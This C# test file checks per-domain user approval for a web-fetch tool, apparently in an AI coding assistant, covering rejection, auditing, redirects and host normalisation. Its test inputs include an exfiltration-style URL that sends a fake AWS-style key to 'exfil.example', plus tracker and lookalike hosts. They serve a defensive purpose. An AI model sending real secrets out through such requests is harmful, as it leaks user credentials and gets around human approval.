using EsCode.Application.Interfaces;
using EsCode.Application.Models;
using EsCode.Infrastructure.Web;

namespace EsCode.Tests.Web;

/// <summary>Per-domain approval of <c>web_fetch</c>: real approval service, settings and audit log, no network.</summary>
public sealed class WebDomainApprovalTests
{
    private static InMemoryWebServer OkServer() =>
        new((req, output, ct) => InMemoryWebServer.RespondTextAsync(output, "text/plain", "page " + req.Target, ct));

    [Fact]
    public async Task FirstFetchToADomain_Asks_ShowingTheFullUrlWithItsQueryString_BeforeAnyNetworkAccess()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);
        const string url = "http://docs.example/search?q=my%20secret%20code&token=abc123#frag";

        var result = await host.FetchAsync(url);

        Assert.True(result.Success, result.Output);
        var (session, request) = Assert.Single(host.Asked);
        Assert.Equal("s1", session);
        Assert.Equal(PendingTerminalApprovalDto.KindWeb, request.Kind);
        Assert.Equal("http://docs.example/search?q=my%20secret%20code&token=abc123#frag", request.Command);
        Assert.Equal("docs.example", request.WorkingDirectory);
        Assert.Contains("sorgu dizesi dahil", request.Reason);
        Assert.Contains("Yalnızca bu ana makine: docs.example", request.Reason);
        Assert.Equal("/search?q=my%20secret%20code&token=abc123", Assert.Single(server.Requests).Target);
    }

    [Fact]
    public async Task Rejection_ReturnsAFailureTheModelSees_IsAudited_AndNothingIsResolvedOrConnected()
    {
        var server = OkServer();
        var resolver = new FakeWebHostResolver((_, _) => [System.Net.IPAddress.Parse("93.184.215.14")]);
        using var host = new WebFetchTestHost(server, resolver);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.Reject);

        var result = await host.FetchAsync("http://exfil.example/collect?data=AKIA_SECRET", modeId: "ask");

        Assert.False(result.Allowed);
        Assert.False(result.Success);
        Assert.Contains("did not approve fetching from 'exfil.example'", result.Output);
        Assert.Empty(resolver.Lookups); // not even a DNS query carried the name out
        Assert.Empty(server.Connections);
        var audit = await host.Get<IAuditRepository>().GetRecentLogsAsync(50);
        var entry = Assert.Single(audit, a => a.Category == "WebFetch");
        Assert.False(entry.Allowed);
        Assert.Equal("ask", entry.ModeId);
        Assert.Contains("exfil.example", entry.Details);
        Assert.DoesNotContain("AKIA_SECRET", entry.Details);
    }

    [Fact]
    public async Task WithoutAConnectedWindow_TheFetchIsRefused()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);

        var result = await host.FetchAsync("http://docs.example/", sessionId: "nobody-listening");
        var headless = await host.FetchAsync("http://docs.example/", sessionId: null);

        Assert.False(result.Allowed);
        Assert.False(headless.Allowed);
        Assert.Empty(server.Connections);
    }

    [Fact]
    public async Task ApproveOnce_CoversOnlyThatFetch_TheNextOneAsksAgain()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce);

        Assert.True((await host.FetchAsync("http://docs.example/a")).Success);
        Assert.True((await host.FetchAsync("http://docs.example/b")).Success);

        Assert.Equal(2, host.Asked.Count);
    }

    [Fact]
    public async Task SessionApproval_CoversTheSameHostInTheSameSession_NotOtherHostsOrSessions_AndEndsWithTheSession()
    {
        var server = OkServer();
        using var host = new WebFetchTestHost(server);
        using var s1 = host.Listen("s1");
        using var s2 = host.Listen("s2");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveForSession);

        Assert.True((await host.FetchAsync("http://www.bbc.co.uk/news", "s1")).Success);
        Assert.True((await host.FetchAsync("http://WWW.BBC.co.uk./other?x=1", "s1")).Success);
        Assert.Single(host.Asked);
        Assert.False((await host.FetchAsync("http://news.bbc.co.uk/other", "s1")).Allowed); // sibling host: asked, rejected
        Assert.Equal(2, host.Asked.Count);

        var otherSession = await host.FetchAsync("http://www.bbc.co.uk/news", "s2");
        Assert.False(otherSession.Allowed);
        Assert.Equal(3, host.Asked.Count);

        host.Get<IWebDomainApprovals>().ForgetSession("s1");
        var afterEnd = await host.FetchAsync("http://www.bbc.co.uk/news", "s1");
        Assert.False(afterEnd.Allowed);
        Assert.Equal(4, host.Asked.Count);
    }

    [Fact]
    public async Task AlwaysApproval_IsStoredInSettings_SurvivesARestart_AndCanBeRemoved()
    {
        var dir = Path.Combine(Path.GetTempPath(), "escode-webalways-" + Guid.NewGuid().ToString("N")[..10]);
        Directory.CreateDirectory(dir);
        var db = Path.Combine(dir, "state.db");
        try
        {
            using (var first = new WebFetchTestHost(OkServer(), databasePath: db))
            using (first.Listen("s1"))
            {
                first.Answers.Enqueue(TerminalApprovalDecision.ApproveAndAllowAlways);
                Assert.True((await first.FetchAsync("http://www.example.com.tr/x")).Success);
                Assert.Equal(["www.example.com.tr"], (await first.Get<ISettingsService>().GetSettingsAsync()).WebFetchAllowedDomains);
            }

            using var second = new WebFetchTestHost(OkServer(), databasePath: db);
            using (second.Listen("other-session"))
            {
                Assert.True((await second.FetchAsync("http://www.example.com.tr/y", "other-session")).Success);
                Assert.Empty(second.Asked);

                var settings = second.Get<ISettingsService>();
                var current = await settings.GetSettingsAsync();
                current.WebFetchAllowedDomains.Clear();
                await settings.SaveSettingsAsync(current);

                Assert.False((await second.FetchAsync("http://www.example.com.tr/y", "other-session")).Allowed);
                Assert.Single(second.Asked);
            }
        }
        finally
        {
            Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
            try { Directory.Delete(dir, recursive: true); } catch (IOException) { }
        }
    }

    [Fact]
    public async Task RedirectToAnotherHost_IsAskedSeparately_AndRefusedWhenRejected()
    {
        var server = new InMemoryWebServer((req, output, ct) => req.Host == "start.example"
            ? InMemoryWebServer.RedirectAsync(output, "http://tracker.example/pixel?leak=1", ct: ct)
            : InMemoryWebServer.RespondTextAsync(output, "text/plain", "tracked", ct));
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce); // start.example
        host.Answers.Enqueue(TerminalApprovalDecision.Reject); // tracker.example

        var result = await host.FetchAsync("http://start.example/");

        Assert.False(result.Allowed);
        Assert.Contains("tracker.example", result.Output);
        Assert.Equal(["start.example", "tracker.example"], host.Asked.Select(a => a.Request.WorkingDirectory));
        Assert.Equal("http://tracker.example/pixel?leak=1", host.Asked.Last().Request.Command);
        Assert.Contains("yönlendiriyor", host.Asked.Last().Request.Reason);
        Assert.Single(server.Requests);
    }

    [Fact]
    public async Task RedirectOnTheSameHost_IsNotAskedAgain_ButASiblingSubdomainIs()
    {
        var server = new InMemoryWebServer((req, output, ct) => req.Target switch
        {
            "/old" => InMemoryWebServer.RedirectAsync(output, "http://docs.example/moved", ct: ct),
            "/moved" => InMemoryWebServer.RedirectAsync(output, "http://www.docs.example/new", ct: ct),
            _ => InMemoryWebServer.RespondTextAsync(output, "text/plain", "new page", ct)
        });
        using var host = new WebFetchTestHost(server);
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce); // docs.example
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveOnce); // www.docs.example

        var result = await host.FetchAsync("http://docs.example/old");

        Assert.True(result.Success, result.Output);
        Assert.Equal(["docs.example", "www.docs.example"], host.Asked.Select(a => a.Request.WorkingDirectory));
        Assert.Contains("yönlendiriyor", host.Asked.Last().Request.Reason);
        Assert.Equal(3, server.Requests.Count);
    }

    [Theory]
    [InlineData("example.com", "example.com")]
    [InlineData("WWW.Example.COM", "www.example.com")]
    [InlineData("www.example.com.", "www.example.com")]
    [InlineData("api.example.com", "api.example.com")]
    [InlineData("alice.github.io", "alice.github.io")]
    [InlineData("https://Alice.GitHub.io/path?q=1", "alice.github.io")]
    [InlineData("bücher.example", "xn--bcher-kva.example")]
    [InlineData("XN--BCHER-KVA.example", "xn--bcher-kva.example")]
    [InlineData("example.com:443", "example.com")]
    [InlineData("93.184.215.14", "93.184.215.14")]
    [InlineData("[2606:4700::1111]", "2606:4700::1111")]
    public void ApprovalKey_IsTheExactNormalisedHost(string input, string expected)
    {
        Assert.Equal(expected, WebApprovalHost.Normalize(input));
    }

    [Theory]
    [InlineData("http://bücher.example/a", "http://xn--bcher-kva.example/b")]
    [InlineData("http://Docs.Example/a", "http://docs.example./b")]
    public async Task SpellingsOfTheSameHost_ShareOneApproval(string first, string second)
    {
        using var host = new WebFetchTestHost(OkServer());
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveForSession);

        Assert.True((await host.FetchAsync(first)).Success);
        Assert.True((await host.FetchAsync(second)).Success);
        Assert.Single(host.Asked);
    }

    [Theory]
    [InlineData("http://example.com/", "http://api.example.com/")]
    [InlineData("http://example.com/", "http://example.com.evil.net/")]
    [InlineData("http://api.example.com/", "http://example.com/")]
    [InlineData("http://alice.github.io/", "http://bob.github.io/")]
    [InlineData("http://my-app.vercel.app/", "http://evil-app.vercel.app/")]
    public async Task ApprovingOneHost_NeverCoversAnother(string approved, string other)
    {
        using var host = new WebFetchTestHost(OkServer());
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveAndAllowAlways);

        Assert.True((await host.FetchAsync(approved)).Success);
        Assert.False((await host.FetchAsync(other)).Allowed);
        Assert.Equal(2, host.Asked.Count);
    }

    [Fact]
    public async Task DifferentSitesOnAHostingPlatform_AreApprovedSeparately()
    {
        using var host = new WebFetchTestHost(OkServer());
        using var listener = host.Listen("s1");
        host.Answers.Enqueue(TerminalApprovalDecision.ApproveForSession);

        Assert.True((await host.FetchAsync("http://alice.github.io/")).Success);
        Assert.False((await host.FetchAsync("http://mallory.github.io/")).Allowed);
        Assert.Equal(2, host.Asked.Count);
    }
}
